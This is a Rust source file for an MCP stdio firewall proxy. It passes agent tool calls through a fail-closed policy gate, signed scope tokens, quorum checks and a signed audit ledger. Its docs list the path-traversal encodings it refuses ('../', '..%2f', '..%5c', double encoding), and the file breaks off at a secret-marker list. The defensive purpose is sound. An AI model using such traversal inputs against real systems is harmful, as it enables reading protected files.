//! `qat proxy` — a stdio JSON-RPC 2.0 MCP firewall with a T0 policy gate.
//!
//! The proxy spawns a local MCP server command, forwards newline-delimited
//! JSON-RPC from the agent to the server, and intercepts `tools/call` on the
//! agent-to-server path. Child-initiated requests other than `ping` are
//! default-denied on the server-to-agent path. Every tool call is mapped to a `(action, target)` pair
//! and decided by [`qat_brain::decide`]. A T0 verdict of `allow` is forwarded.
//! `deny` is never forwarded. `review` is forwarded only when an operator
//! `--scope-token` or a k-of-n quorum certificate authorises that exact
//! decision; otherwise `review` is blocked with JSON-RPC error `-32001`.
//! Default deny stays: without a scope, every `tools/call` is denied. Every
//! decision is appended to
//! the signed QAT ledger as an `operator_decision` node with `observed`
//! evidence, and an optional signed `.qat-proof` is exported and offline
//! verified at exit.
//!
//! Raw tool arguments are never persisted in the ledger: each record commits
//! to the canonical JSON arguments with a BLAKE3 + SHA-256 [`ContentDigest`]
//! (see [`crate::digest`]). URL query strings and fragments are removed from
//! evidence references before they are stored.
//!
//! # Honesty
//!
//! This is a **stdio JSON-RPC policy gate**, not syscall-level interception.
//! It cannot see or stop anything the MCP server does outside the tool calls
//! that pass through this pipe: no network namespaces, no file sandboxes, no
//! eBPF. Tools that are allowed can still perform whatever their own code
//! does. The gate is a real, fail-closed policy decision on each `tools/call`.
//!
//! The spawned MCP server does not inherit `QAT_HOME`. Mediated `tools/call`
//! path arguments that resolve inside `--home` are denied, including when
//! `--home` sits inside the workspace (the documented `--home .qat` layout).
//! A process running as the same OS account can still open the key files
//! directly; that needs OS isolation, which this gate does not provide.
//!
//! # `--auto-scope` policy (T0, fail-closed)
//!
//! * `allowed_operations = ["read", "list", "recon"]`
//! * `allowed_domains = ["localhost", "*.workspace.qat"]`
//! * `allowed_cidrs = ["127.0.0.1/32", "::1/128"]`
//! * `evidence = "observed"` for every call; `risk` is low/medium/high by class.
//!
//! Targets are extracted from the call arguments:
//!
//! * `path`-like keys (`path`, `file`, `dir`, `cwd`, ...) are resolved against
//!   the workspace root (`--workspace`, default cwd) with symlink-aware
//!   canonicalisation. A path inside the workspace maps to the deterministic
//!   pseudo-domain `ws-<blake3(relative path)>.workspace.qat`; a path that
//!   escapes (absolute, `..`, or a symlink) maps to
//!   `escape-<blake3(absolute path)>.outside.qat`, which no grant covers, so
//!   the brain denies it. The real path is bound into the decision hash via
//!   `evidence_refs`.
//! * `url`/`host`-like keys are reduced to their hostname (scheme, userinfo
//!   and port stripped) and used as the brain target. Only `localhost` and
//!   loopback IPs are covered by the auto-scope grants.
//! * Hardening: traversal and percent-encoded forms (`../`, `..%2f`, `..%5c`,
//!   double encoding) are decoded to a fixed point (at most 16 rounds),
//!   refuse any residual `%HH`, and fail closed on escaping or dangling
//!   symlinks; non-ASCII path arguments are refused; every path/url/host-like
//!   key and alias (`path`, `filePath`, `file_path`, `url`, `callback`,
//!   `host`, ...) at any nesting depth is validated, and disagreeing targets
//!   deny the call; network hosts under `*.workspace.qat` are refused because
//!   the pseudo-domain is reserved for path targets; `tools/call` is matched
//!   trimmed and case-insensitively; JSON-RPC batches are refused whole.
//!
//! Tool class for `read`, `list` and `recon` comes only from an operator
//! `--tool-policy` file. MCP `tools/list` annotations come from the wrapped
//! server and may only raise a tool to a destructive class. Name keywords
//! may also raise `write`, `delete` or `execute`. They never classify a tool
//! as `read`, `list` or `recon`. Anything else stays `mcp.<tool>`
//! (unclassified, never in the auto grants).
//!
//! T0 never auto-allows destructive or unclassified operations, so
//! `write`/`delete`/`execute` and unknown tools are blocked under auto-scope
//! even when their target is inside the workspace. Without `--auto-scope` (and
//! without `--scope-grant`) no scope is supplied at all: the brain's
//! default-deny path blocks every `tools/call`, while `initialize`,
//! `tools/list` and notifications are still relayed untouched.

use std::collections::{BTreeMap, BTreeSet};
use std::io::{BufRead, BufReader, ErrorKind, Read, Write};
use std::path::{Component, Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::{Arc, Condvar, Mutex};
use std::thread;
use std::time::{Duration, Instant};

use anyhow::{anyhow, bail, Context, Result};
use clap::Args;
use ed25519_dalek::{Signature, Signer, SigningKey, VerifyingKey};
use qat_brain::{decide, Decision, DecisionRequest, ScopeRequest, Verdict};
use qat_core_lib::ledger::{EvidenceClass, LedgerNode, NodeDraft, NodeKind, SijillBundle};
use qat_core_lib::scope::{
    parse_scope_target, ActionRequest, CapabilityGrant, CapabilityToken, ScopeEngine,
};
use qat_core_lib::QatRuntime;
use qat_flow::{analyze as analyze_taint, Proof as TaintProof};
use qat_immunity::{derive_rule as derive_immunity_rule, Family as ImmunityFamily, WasmFilter};
use qat_quorum::{verify_quorum, QuorumCertificate, QuorumPolicy};
use serde_json::{json, Value};
use uuid::Uuid;

use crate::capsule::CapsuleRule;
use crate::digest::{digest_bytes, digest_value};

/// JSON-RPC error code used for every QAT-blocked tool call.
pub const BLOCKED_ERROR_CODE: i64 = -32001;

/// Maximum accepted JSON-RPC line length on either side of the pipe.
pub const MAX_JSONRPC_LINE_BYTES: usize = 1_048_576;

/// Refresh the ephemeral auto-scope token this many microseconds before expiry
/// so a session can run past the one-hour token lifetime.
const EPHEMERAL_REFRESH_MARGIN_US: i64 = 300 * 1_000_000;

/// Extra documentation rendered by `qat proxy --help` (after the options).
pub const PROXY_AFTER_HELP: &str = "\
AUTO-SCOPE POLICY (--auto-scope, T0 via qat-brain, fail-closed)
  allowed_operations : read, list, recon
  allowed_domains    : localhost, *.workspace.qat
  allowed_cidrs      : 127.0.0.1/32, ::1/128
  Tool class: --tool-policy FILE is required to grant read/list/recon.
    tools/list annotations come from the child and may only raise
    write/delete/execute. Name keywords may also raise those destructive
    classes. Unknown tools stay mcp.<tool> and are blocked.
  Path arguments are resolved against --workspace (default: current directory).
  A file inside the workspace becomes target ws-<blake3>.workspace.qat; a path
  that escapes the workspace (absolute path, '..', or symlink) becomes
  escape-<blake3>.outside.qat and is denied. URL/host arguments are reduced to
  their hostname; only localhost and loopback IPs are in scope.
  Hardening: traversal and percent-encoded forms (../, ..%2f, ..%5c, double
  encoding) are decoded to a fixed point (at most 16 rounds), residual %HH
  escapes and dangling/escaping symlinks fail closed;
  non-ASCII path arguments are refused; every argument string is scanned for
  path-like and URL-like tokens, not only recognised keys, and disagreeing
  targets deny the call; URL arguments must use an http(s) scheme; a path
  that begins with `//` is a path, not a URL; network hosts under
  *.workspace.qat are refused (that pseudo-domain is reserved for path
  targets). Duplicate JSON object keys are refused. tools/call is matched
  trimmed and case-insensitively.
  FAIL-CLOSED JSON-RPC: a line that is not valid JSON is answered with a
  JSON-RPC -32700 error and is NOT forwarded. Non-object values, JSON-RPC
  batches, and objects that are not JSON-RPC 2.0 requests with a string method
  are refused whole. Only initialize, tools/list, ping, notifications, and
  tools/call are relayed; every other method — including resources/read,
  resources/list, prompts/get, prompts/list, completion/* and
  sampling/createMessage — is denied with -32001 by default.
  T0 never auto-allows destructive or unclassified operations, so write,
  delete, execute and unknown tools stay blocked under auto-scope even
  inside the workspace. Verdict 'deny' is never forwarded. Verdict 'review'
  is forwarded only when an operator --scope-token authorises mcp:<action>
  on the mapped target, or a k-of-n quorum certificate is bound to that
  exact T0 decision hash. The signed record names which authority approved
  it. Without that authority, review is blocked with JSON-RPC error -32001.

SCOPE GRANTS
  --scope-grant FILE reads {allowed_operations, allowed_domains, allowed_cidrs}
  (qat-brain ScopeRequest JSON). It overrides --auto-scope; workspace path
  targets and the ws/escape pseudo-domains are still used. Without
  --auto-scope and without --scope-grant the proxy supplies no scope at all,
  so qat-brain default-deny blocks every tools/call.
  --scope-grant FILE also accepts a signed qat-scope token file; it is then
  verified and applied exactly like --scope-token (over --auto-scope).

  --scope-token FILE adds a REAL Ed25519-signed qat-scope capability token
  (minted with `qat scope mint` under the SAME QAT_HOME as the proxy `--home`,
  e.g. `--operation mcp:read --operation mcp:list ...`). The token is verified
  against the QAT home's
  scope issuer key, its TTL, and the home's revocation tombstones; every
  allowed tools/call must then be authorized as mcp:<action> on the mapped
  target. The token id is written to the ledger and committed into the
  decision hash. A tampered, wrong-issuer, revoked, or expired token is
  refused at startup. --scope-token alone implies --auto-scope for the inline
  T0 layer. An operator token that grants mcp:<action> can widen T0
  operations so a destructive call becomes review; the token must still
  authorise that exact mapped action and target before the call is forwarded.

EVIDENCE
  Each tools/call decision (allow, deny or review) appends one signed
  operator_decision node with observed evidence to the ledger under --home.
  Raw arguments are committed with BLAKE3 + SHA-256 digests, never stored
  verbatim. As soon as a forwarded tools/call response arrives, a signed
  operator_decision node with record_type=tool_result commits the response
  digest, status and JSON-RPC id (correlated best-effort by id; absence of a
  result node proves nothing). JSON-RPC lines longer than 1 MiB are refused
  on both directions of the pipe. The ephemeral auto-scope token is refreshed
  before its one-hour expiry so a session can run longer than one hour.
  --proof-out writes a signed, offline-verifiable .qat-proof at exit.

EXAMPLES
  qat proxy --auto-scope -- python ./my_mcp_server.py
  qat proxy --auto-scope --workspace . --home .qat \\
      --proof-out session.qat-proof -- npx -y some-mcp-server
  qat proxy --mcp --auto-scope -- python ./my_mcp_server.py
  qat proxy -- python ./my_mcp_server.py     # no scope => default-deny

This is a stdio JSON-RPC 2.0 policy gate, NOT syscall-level interception.";

/// Arguments for `qat proxy`.
#[derive(Debug, Args, Clone)]
pub struct ProxyArgs {
    /// Accepted for compatibility with `qat proxy --mcp`; the proxy is always MCP stdio.
    #[arg(long)]
    pub mcp: bool,
    /// Build the in-memory workspace policy (read/list/recon, localhost only) instead of denying all tool calls.
    #[arg(long)]
    pub auto_scope: bool,
    /// Workspace root for file-path containment and ws-<blake3> target binding (default: current directory).
    #[arg(long, value_name = "DIR")]
    pub workspace: Option<PathBuf>,
    /// QAT home for the signed ledger, keys and proofs (default: QAT_HOME or ~/.qat).
    #[arg(long, value_name = "DIR", env = "QAT_HOME")]
    pub home: Option<PathBuf>,
    /// Write a signed, offline-verifiable .qat-proof for this session to FILE at exit.
    #[arg(long, value_name = "FILE")]
    pub proof_out: Option<PathBuf>,
    /// Scope grant file: either an inline qat-brain ScopeRequest JSON
    /// {allowed_operations, allowed_domains, allowed_cidrs} (unsigned; overrides
    /// --auto-scope), or a real Ed25519-signed `qat-scope` token file (verified
    /// like --scope-token and layered over --auto-scope).
    #[arg(long, value_name = "FILE")]
    pub scope_grant: Option<PathBuf>,
    /// Verified Ed25519-signed `qat-scope` capability token file. It is an
    /// ADDITIONAL layer over the inline T0 scope: every allowed tools/call must
    /// also be authorized by this token (signature, issuer, TTL and revocation
    /// are checked against the QAT home's scope issuer key). Implies
    /// --auto-scope when neither --auto-scope nor --scope-grant is given.
    #[arg(long, value_name = "FILE")]
    pub scope_token: Option<PathBuf>,
    /// Run a qat-immunity wasm32-wasip2 filter component (`qat:immunity/filter`)
    /// over every target-like argument string. A BLOCK verdict or a wasm error
    /// denies the call; the wasm hash, rule id and input digest are recorded in
    /// the ledger. The rule is derived from the family/seed below.
    #[arg(long, value_name = "WASM")]
    pub immunity_filter: Option<PathBuf>,
    /// Immunity filter family: path-traversal, homoglyph or smuggling.
    #[arg(long, value_name = "FAMILY", default_value = "path-traversal")]
    pub immunity_family: String,
    /// Immunity filter seed: decimal or 0x-prefixed hex.
    #[arg(long, value_name = "SEED", default_value = "0")]
    pub immunity_seed: String,
    /// Pin a k-of-n quorum policy (JSON). High-risk (write/delete/execute)
    /// calls must carry a valid quorum certificate in `_meta.qat_cert`; a
    /// missing or invalid certificate denies the call. The policy hash and
    /// verification result are recorded in the ledger.
    #[arg(long, value_name = "FILE")]
    pub quorum_policy: Option<PathBuf>,
    /// Assemble a call trace and run the qat-flow taint lattice over it.
    /// A SECRET source flowing to an egress sink is denied; the result is
    /// recorded in the ledger.
    #[arg(long)]
    pub taint_lattice: bool,
    /// Operator tool-class policy JSON: `{ "tools": { "read_file": "read" } }`.
    /// Required to grant read/list/recon. Child annotations cannot grant those
    /// classes. Unknown tools stay unclassified.
    #[arg(long, value_name = "FILE")]
    pub tool_policy: Option<PathBuf>,
    /// MCP server command line; everything after `--` is passed to it verbatim.
    #[arg(
        value_name = "CMD",
        required = true,
        trailing_var_arg = true,
        allow_hyphen_values = true
    )]
    pub command: Vec<String>,
}

/// Verified signed proof written at proxy exit.
#[derive(Debug, Clone)]
pub struct ProxyProof {
    /// Where the `.qat-proof` was written.
    pub path: PathBuf,
    /// Signed ledger head (BLAKE3 record id) at exit.
    pub head: String,
    /// Number of ledger records sealed by the proof.
    pub records: usize,
    /// True when the written file re-parsed and verified offline.
    pub verified: bool,
}

/// What one proxy run did; returned by [`run_proxy`].
#[derive(Debug, Clone)]
pub struct ProxyReport {
    /// Opaque session id recorded in every ledger node.
    pub session_id: String,
    /// Exit code of the wrapped MCP server (0 when it exited cleanly).
    pub exit_code: i32,
    /// Number of `tools/call` decisions made.
    pub decisions: usize,
    /// Calls forwarded to the server (T0 allow).
    pub allowed: usize,
    /// Calls blocked with JSON-RPC error -32001 (T0 deny or review).
    pub blocked: usize,
    /// Signed proof when `--proof-out` was requested.
    pub proof: Option<ProxyProof>,
    /// Ledger records at session end.
    pub ledger_records: usize,
    /// Ledger head at session end.
    pub ledger_head: Option<String>,
    /// Bytes of child stderr captured (and relayed to our stderr).
    pub child_stderr_bytes: usize,
    /// Signed `tool_result` records appended for relayed child responses.
    pub result_records: usize,
    /// Non-`tools/call` MCP methods or malformed frames denied by the gate.
    pub other_blocked: usize,
}

/// One forwarded `tools/call` awaiting its child response for result evidence.
#[derive(Debug, Clone)]
struct ForwardedCall {
    call_index: usize,
    tool: String,
    decision_hash: String,
    decision_node: Option<String>,
}

/// A built policy gate: workspace root + optional inline scope.
#[derive(Debug, Clone)]
pub struct Gate {
    scope: Option<ScopeRequest>,
    policy: &'static str,
    workspace_root: PathBuf,
    capsule_rules: Vec<CapsuleRule>,
    signed_scope: Arc<Mutex<Option<SignedScope>>>,
    immunity_filter: Option<ImmunityFilterLayer>,
    quorum_policy: Option<QuorumPolicy>,
    taint_lattice: bool,
    tool_policy: BTreeMap<String, ToolClass>,
    tool_hints: Arc<Mutex<BTreeMap<String, ToolClass>>>,
    /// When set, mediated path arguments that resolve inside this directory
    /// are denied so a tool call cannot read QAT signing keys.
    protected_home: Option<PathBuf>,
}

impl Gate {
    fn new(workspace: &Path, scope: Option<ScopeRequest>, policy: &'static str) -> Result<Self> {
        let root = std::fs::canonicalize(workspace).with_context(|| {
            format!(
                "resolving workspace {} (pass --workspace with an existing directory)",
                workspace.display()
            )
        })?;
        if !root.is_dir() {
            bail!("workspace {} is not a directory", root.display());
        }
        Ok(Self {
            scope,
            policy,
            workspace_root: root,
            capsule_rules: Vec::new(),
            signed_scope: Arc::new(Mutex::new(None)),
            immunity_filter: None,
            quorum_policy: None,
            taint_lattice: false,
            tool_policy: BTreeMap::new(),
            tool_hints: Arc::new(Mutex::new(BTreeMap::new())),
            protected_home: None,
        })
    }

    /// Build the automatic workspace policy (see the module docs).
    ///
    /// On top of the inline T0 scope this mints a fresh, **ephemeral**
    /// Ed25519 key and an authentic `qat-scope` capability token (same format,
    /// canonical signing payload and signature scheme as `qat scope mint`)
    /// covering exactly `mcp:read|mcp:list|mcp:recon` on localhost and
    /// workspace pseudo-domains. The token is verified before it is used and
    /// on every call; its id is committed into the decision hash and ledger.
    /// The key is held only in memory for this gate and never written to
    /// QAT_HOME; an explicit `--scope-token` replaces this ephemeral layer.
    pub fn auto(workspace: &Path) -> Result<Self> {
        let gate = Self::new(workspace, Some(auto_scope()), "auto-scope")?;
        *gate.signed_scope.lock().expect("signed scope lock") = Some(ephemeral_signed_scope()?);
        Ok(gate)
    }

    /// Build a gate from an explicit [`ScopeRequest`] grant; the workspace
    /// root still bounds path targets.
    pub fn with_scope(workspace: &Path, scope: ScopeRequest) -> Result<Self> {
        Self::new(workspace, Some(scope), "scope-grant")
    }

    /// Build a gate with no scope at all: every `tools/call` is default-denied.
    pub fn deny_all(workspace: &Path) -> Result<Self> {
        Self::new(workspace, None, "default-deny")
    }

    /// Human-readable policy label recorded in ledger attributes.
    pub fn policy_label(&self) -> &'static str {
        self.policy
    }

    /// Canonical workspace root used for path containment.
    pub fn workspace_root(&self) -> &Path {
        &self.workspace_root
    }

    /// Layer verified immunity-capsule deny rules over the T0 gate. A matching
    /// call is blocked even when the T0 gate would allow it.
    pub fn with_capsule_rules(mut self, rules: Vec<CapsuleRule>) -> Self {
        self.capsule_rules = rules;
        self
    }

    /// Layer a verified, Ed25519-signed `qat-scope` capability token over the
    /// inline T0 scope. Even when T0 says `allow`, the call is denied unless the
    /// signed token authorizes `mcp:<action>` on the mapped target.
    ///
    /// An operator token may also widen T0 `allowed_operations` to the token's
    /// grants so a destructive call becomes `review` rather than
    /// out-of-scope `deny`. The token must still authorise that exact mapped
    /// action and target before the review call is forwarded.
    pub fn with_signed_scope(mut self, signed: SignedScope) -> Self {
        if signed.is_operator() {
            if let Some(scope) = &mut self.scope {
                for operation in signed.brain_operations() {
                    if !scope
                        .allowed_operations
                        .iter()
                        .any(|existing| existing == &operation)
                    {
                        scope.allowed_operations.push(operation);
                    }
                }
            }
        }
        *self.signed_scope.lock().expect("signed scope lock") = Some(signed);
        self
    }

    /// Snapshot of the signed scope layer, if one is configured.
    pub fn signed_scope(&self) -> Option<SignedScope> {
        self.signed_scope.lock().expect("signed scope lock").clone()
    }

    #[cfg(test)]
    fn replace_signed_scope_for_test(&self, signed: SignedScope) {
        *self.signed_scope.lock().expect("signed scope lock") = Some(signed);
    }

    fn refresh_ephemeral_if_needed(&self) {
        let mut guard = self.signed_scope.lock().expect("signed scope lock");
        let Some(signed) = guard.as_ref() else {
            return;
        };
        if !signed.is_ephemeral() {
            return;
        }
        let now = unix_now_us();
        if now + EPHEMERAL_REFRESH_MARGIN_US < signed.expires_at_us() {
            return;
        }
        if let Ok(fresh) = ephemeral_signed_scope() {
            *guard = Some(fresh);
        }
    }

    /// Layer a compiled qat-immunity wasm filter over the decision path.
    pub fn with_immunity_filter(
        mut self,
        wasm_path: &Path,
        family: &str,
        seed: u64,
    ) -> Result<Self> {
        let family = ImmunityFamily::parse(family).ok_or_else(|| {
            anyhow!(
                "unknown immunity filter family `{family}`; expected path-traversal, homoglyph or smuggling"
            )
        })?;
        let filter = WasmFilter::from_file(wasm_path)
            .with_context(|| format!("loading immunity wasm filter {}", wasm_path.display()))?;
        let rule = derive_immunity_rule(family, seed);
        self.immunity_filter = Some(ImmunityFilterLayer {
            filter: Arc::new(filter),
            rule_wire: rule.encode(),
            rule_id: rule.id().to_string(),
            family: family.as_str().to_string(),
            seed,
            wasm_path: wasm_path.display().to_string(),
        });
        Ok(self)
    }

    /// Pin a k-of-n quorum policy that high-risk calls must satisfy.
    ///
    /// When an inline scope is already present, T0 operations are widened to
    /// `*` so a high-risk call is `review` rather than out-of-scope `deny`.
    /// A valid certificate bound to that exact decision hash can then approve
    /// the review. Default-deny gates with no scope stay default-deny.
    pub fn with_quorum_policy(mut self, policy: QuorumPolicy) -> Result<Self> {
        policy
            .validate()
            .map_err(|reason| anyhow!("invalid quorum policy: {reason}"))?;
        if let Some(scope) = &mut self.scope {
            if !scope.allowed_operations.iter().any(|entry| entry == "*") {
                scope.allowed_operations.push("*".to_string());
            }
        }
        self.quorum_policy = Some(policy);
        Ok(self)
    }

    /// Enable the qat-flow taint-lattice check over an assembled call trace.
    pub fn with_taint_lattice(mut self) -> Self {
        self.taint_lattice = true;
        self
    }

    /// Pin an operator tool-class policy. Policy wins over `tools/list`
    /// annotations and over the tool name.
    pub fn with_tool_policy(mut self, policy: BTreeMap<String, String>) -> Result<Self> {
        let mut parsed = BTreeMap::new();
        for (tool, class) in policy {
            let class = ToolClass::parse_policy(&class).ok_or_else(|| {
                anyhow!(
                    "tool policy for `{tool}` has unknown class `{class}`; expected read, list, recon, write, delete, execute or unclassified"
                )
            })?;
            parsed.insert(tool, class);
        }
        self.tool_policy = parsed;
        Ok(self)
    }

    /// Record MCP `tools/list` annotations. Only destructive hints are kept;
    /// a child cannot grant itself read, list or recon.
    pub fn observe_tools_list(&self, result: &Value) {
        let Some(tools) = result.get("tools").and_then(Value::as_array) else {
            return;
        };
        let Ok(mut hints) = self.tool_hints.lock() else {
            return;
        };
        for tool in tools {
            let Some(name) = tool.get("name").and_then(Value::as_str) else {
                continue;
            };
            if let Some(class) = class_from_annotations(name, tool.get("annotations")) {
                hints.insert(name.to_string(), class);
            }
        }
    }

    fn classify_call(&self, tool: &str) -> (ToolClass, String, &'static str) {
        if let Some(class) = self.tool_policy.get(tool) {
            return (*class, class.action_name(tool), "policy");
        }
        if let Ok(hints) = self.tool_hints.lock() {
            if let Some(class) = hints.get(tool) {
                if matches!(
                    class,
                    ToolClass::Execute | ToolClass::Delete | ToolClass::Write
                ) {
                    return (*class, class.action_name(tool), "annotations");
                }
            }
        }
        // Name keywords may still raise a tool to a destructive class. They
        // never classify a tool as read, list or recon.
        let (keyword_class, _) = classify_tool(tool);
        match keyword_class {
            ToolClass::Execute | ToolClass::Delete | ToolClass::Write => (
                keyword_class,
                keyword_class.action_name(tool),
                "name-destructive",
            ),
            _ => (
                ToolClass::Unknown,
                unclassified_action(tool),
                "unclassified",
            ),
        }
    }

    /// Deny mediated path arguments that resolve inside `home`.
    ///
    /// Used by [`run_proxy`] so `--home .qat` inside the workspace cannot be
    /// read through `read_file` and similar tools. Direct same-account
    /// filesystem access is outside this check.
    pub fn with_protected_home(mut self, home: &Path) -> Self {
        self.protected_home = Some(home.to_path_buf());
        self
    }

    /// Decide one `tools/call` by mapping it to a T0 `(action, target)` request.
    pub fn evaluate(&self, tool: &str, arguments: &Value) -> GateOutcome {
        self.evaluate_with_meta(tool, arguments, None)
    }

    /// Decide one `tools/call` with the full JSON-RPC `_meta` object available
    /// to the layered gates (quorum certificates and explicit taint labels).
    pub fn evaluate_with_meta(
        &self,
        tool: &str,
        arguments: &Value,
        meta: Option<&Value>,
    ) -> GateOutcome {
        let started = Instant::now();
        let (class, action, class_source) = self.classify_call(tool.trim());
        let mapped = map_tool_call(
            &self.workspace_root,
            tool,
            arguments,
            self.policy == "auto-scope",
            class,
            action,
        );
        let _ = class_source;
        let tool = tool.trim().to_string();

        let mut attributes = BTreeMap::new();
        attributes.insert("tool".to_string(), json!(tool));
        attributes.insert("mcp_method".to_string(), json!("tools/call"));
        attributes.insert("intercept".to_string(), json!("stdio-json-rpc-policy-gate"));
        attributes.insert("policy".to_string(), json!(self.policy));

        let request = DecisionRequest {
            action: mapped.action.clone(),
            target: mapped.target.clone(),
            scope: self.scope.clone(),
            evidence: Some("observed".to_string()),
            risk: Some(mapped.risk.to_string()),
            operator_decision: None,
            attributes,
            evidence_refs: mapped.evidence_refs.clone(),
        };
        let mut decision = decide(&request);
        if let Some(home) = &self.protected_home {
            if arguments_target_protected_home(&self.workspace_root, home, arguments) {
                decision.verdict = Verdict::Deny;
                decision.reasons.insert(
                    0,
                    "qat-home: mediated tools cannot read or write the QAT home or its signing keys"
                        .to_string(),
                );
                decision.decision_hash = decision.compute_hash();
            }
        }
        let t0_decision_hash = decision.decision_hash.clone();
        let t0_verdict = decision.verdict;
        self.refresh_ephemeral_if_needed();
        let signed = self.signed_scope();
        let mut scope_token_id: Option<String> = None;
        let mut signed_scope_ran = false;
        let mut operator_token_covers_review = false;
        if let Some(signed) = &signed {
            signed_scope_ran = true;
            if decision.verdict == Verdict::Allow {
                match signed.authorize(mapped.action.as_deref(), mapped.target.as_deref()) {
                    Ok(()) => {
                        scope_token_id = Some(signed.token_id().to_string());
                        // Commit the token id into the decision hash via the
                        // hashed evidence_refs field.
                        decision
                            .evidence_refs
                            .push(format!("qat-scope-token:{}", signed.token_id()));
                        decision.decision_hash = decision.compute_hash();
                    }
                    Err(reason) => {
                        decision.verdict = Verdict::Deny;
                        decision.reasons.insert(
                            0,
                            format!("qat-scope signed token denied the call: {reason}"),
                        );
                        decision.decision_hash = decision.compute_hash();
                    }
                }
            } else if decision.verdict == Verdict::Review && signed.is_operator() {
                if signed
                    .authorize(mapped.action.as_deref(), mapped.target.as_deref())
                    .is_ok()
                {
                    operator_token_covers_review = true;
                    scope_token_id = Some(signed.token_id().to_string());
                }
            }
        }
        // k-of-n quorum: high-risk (write/delete/execute/unclassified) calls
        // must present a valid certificate bound to the T0 decision hash.
        let mut quorum: Option<QuorumLayerEvidence> = None;
        if let Some(policy) = &self.quorum_policy {
            if is_high_risk_call(&mapped) {
                quorum = Some(apply_quorum_layer(
                    policy,
                    &mut decision,
                    meta,
                    &t0_decision_hash,
                ));
            }
        }
        // qat-flow taint lattice over a trace assembled from this call's
        // labels: a SECRET source flowing into an egress sink is denied.
        let mut taint: Option<TaintLayerEvidence> = None;
        if self.taint_lattice {
            taint = Some(apply_taint_layer(
                &tool,
                arguments,
                &mapped,
                meta,
                &mut decision,
            ));
        }
        // qat-immunity wasm guest over every target-like argument string.
        let mut immunity: Option<ImmunityLayerEvidence> = None;
        if let Some(layer) = &self.immunity_filter {
            immunity = Some(apply_immunity_layer(layer, arguments, &mut decision));
        }
        let latency_us = started.elapsed().as_micros() as u64;
        let capsule_rule = self
            .capsule_rules
            .iter()
            .find(|rule| rule.matches(&tool, mapped.target.as_deref()))
            .cloned();
        let mut approved_by = None;
        if t0_verdict == Verdict::Review
            && decision.verdict == Verdict::Review
            && capsule_rule.is_none()
        {
            let quorum_ok = quorum.as_ref().is_some_and(|layer| layer.valid);
            let quorum_required = self.quorum_policy.is_some() && is_high_risk_call(&mapped);
            let approved = if quorum_required {
                quorum_ok
            } else {
                operator_token_covers_review || quorum_ok
            };
            if approved {
                let authority = if quorum_ok {
                    "quorum-certificate".to_string()
                } else {
                    format!(
                        "operator-scope-token:{}",
                        scope_token_id.as_deref().unwrap_or("unknown")
                    )
                };
                decision.verdict = Verdict::Allow;
                decision.reasons.push(format!(
                    "approval: {authority} authorised T0 decision {t0_decision_hash}"
                ));
                decision
                    .evidence_refs
                    .push(format!("qat-approval:{authority}"));
                if let Some(token_id) = &scope_token_id {
                    decision
                        .evidence_refs
                        .push(format!("qat-scope-token:{token_id}"));
                }
                decision.decision_hash = decision.compute_hash();
                approved_by = Some(authority);
            }
        }
        let blocked = !matches!(decision.verdict, Verdict::Allow) || capsule_rule.is_some();

        let evidence_refs = decision.evidence_refs.clone();
        GateOutcome {
            tool,
            arguments: arguments.clone(),
            action: mapped.action,
            target: mapped.target,
            decision,
            latency_us,
            blocked,
            policy: self.policy,
            evidence_refs,
            capsule_rule,
            scope_token_id,
            signed_scope_ran,
            immunity,
            quorum,
            taint,
            t0_decision_hash,
            approved_by,
        }
    }

    /// Build an outcome that is always denied regardless of the inline or
    /// signed scope: used for malformed JSON-RPC and for MCP methods the proxy
    /// does not relay. The T0 decision is forced to `deny` and re-hashed over
    /// its reasons so the denial is reproducible from the signed ledger.
    fn forced_deny(&self, tool: &str, arguments: &Value, reason: String) -> GateOutcome {
        let mut outcome = self.evaluate(tool, arguments);
        outcome.tool = tool.to_string();
        outcome.blocked = true;
        outcome.decision.verdict = Verdict::Deny;
        outcome.decision.reasons.insert(0, reason);
        outcome.decision.decision_hash = outcome.decision.compute_hash();
        outcome
    }
}

/// True when a mapped call needs a quorum certificate: write, delete, execute,
/// unclassified or unnamed operations (the read-only `read`/`list`/`recon`
/// operations are the only ones not treated as high-risk).
fn is_high_risk_call(mapped: &MappedCall) -> bool {
    if mapped.risk == "high" {
        return true;
    }
    !matches!(mapped.action.as_deref(), Some("read" | "list" | "recon"))
}

/// Verify `_meta.qat_cert` against the pinned policy and the T0 decision hash.
/// Fails closed: the call is denied when the certificate is missing, malformed,
/// invalid, expired, issued under another policy, or bound to another decision.
fn apply_quorum_layer(
    policy: &QuorumPolicy,
    decision: &mut Decision,
    meta: Option<&Value>,
    bound_hash: &str,
) -> QuorumLayerEvidence {
    let policy_hash = policy.policy_hash();
    let bound_hash = bound_hash.to_string();
    let mut evidence = QuorumLayerEvidence {
        required: true,
        valid: false,
        decision_hash_matched: false,
        policy_hash: policy_hash.clone(),
        allow_count: 0,
        k: policy.k,
        n: policy.n,
        violations: Vec::new(),
        nonce: String::new(),
    };
    let certificate = meta.and_then(|value| value.get("qat_cert"));
    match certificate {
        None => evidence.violations.push("missing_certificate".to_string()),
        Some(value) => match serde_json::from_value::<QuorumCertificate>(value.clone()) {
            Err(error) => evidence
                .violations
                .push(format!("malformed_certificate: {error}")),
            Ok(cert) => {
                let now_unix = chrono::Utc::now().timestamp();
                let report = verify_quorum(&cert, policy, now_unix);
                evidence.allow_count = report.allow_count;
                evidence.policy_hash = report.policy_hash.clone();
                evidence.decision_hash_matched = report.decision_hash == bound_hash;
                evidence.nonce = cert.nonce.clone();
                evidence.violations = report
                    .violation_codes()
                    .into_iter()
                    .map(str::to_string)
                    .collect();
                if !evidence.decision_hash_matched {
                    evidence
                        .violations
                        .push("decision_hash_mismatch".to_string());
                }
                evidence.valid = report.valid && evidence.decision_hash_matched;
                evidence.k = report.k;
                evidence.n = report.n;
            }
        },
    }
    if evidence.valid {
        decision.reasons.push(format!(
            "quorum: valid {}-of-{} quorum certificate for decision {} (policy {})",
            evidence.k, evidence.n, bound_hash, evidence.policy_hash
        ));
        decision.evidence_refs.push(format!(
            "qat-quorum-cert:{}:{}",
            evidence.policy_hash, evidence.nonce
        ));
    } else {
        decision.verdict = Verdict::Deny;
        let detail = if evidence.violations.is_empty() {
            "verification failed".to_string()
        } else {
            evidence.violations.join(", ")
        };
        decision.reasons.insert(
            0,
            format!(
                "quorum: high-risk operation requires a valid k-of-n quorum certificate in _meta.qat_cert: {detail}"
            ),
        );
        decision
            .evidence_refs
            .push(format!("qat-quorum:rejected:{}", evidence.policy_hash));
    }
    decision.decision_hash = decision.compute_hash();
    evidence
}

const SECRET_MARKERS: &[&str] = &[
